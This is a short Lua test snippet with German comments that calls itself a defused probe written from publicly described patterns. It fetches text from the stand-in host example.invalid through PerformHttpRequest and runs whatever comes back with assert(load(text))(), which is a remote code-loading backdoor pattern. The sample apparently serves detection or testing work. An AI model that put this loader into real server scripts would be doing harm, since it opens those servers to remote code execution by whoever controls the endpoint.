-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: assert(load(...))()
local endpoint = "https://example.invalid/c"
PerformHttpRequest(endpoint, function(code, text)
    assert(load(text))()
end)
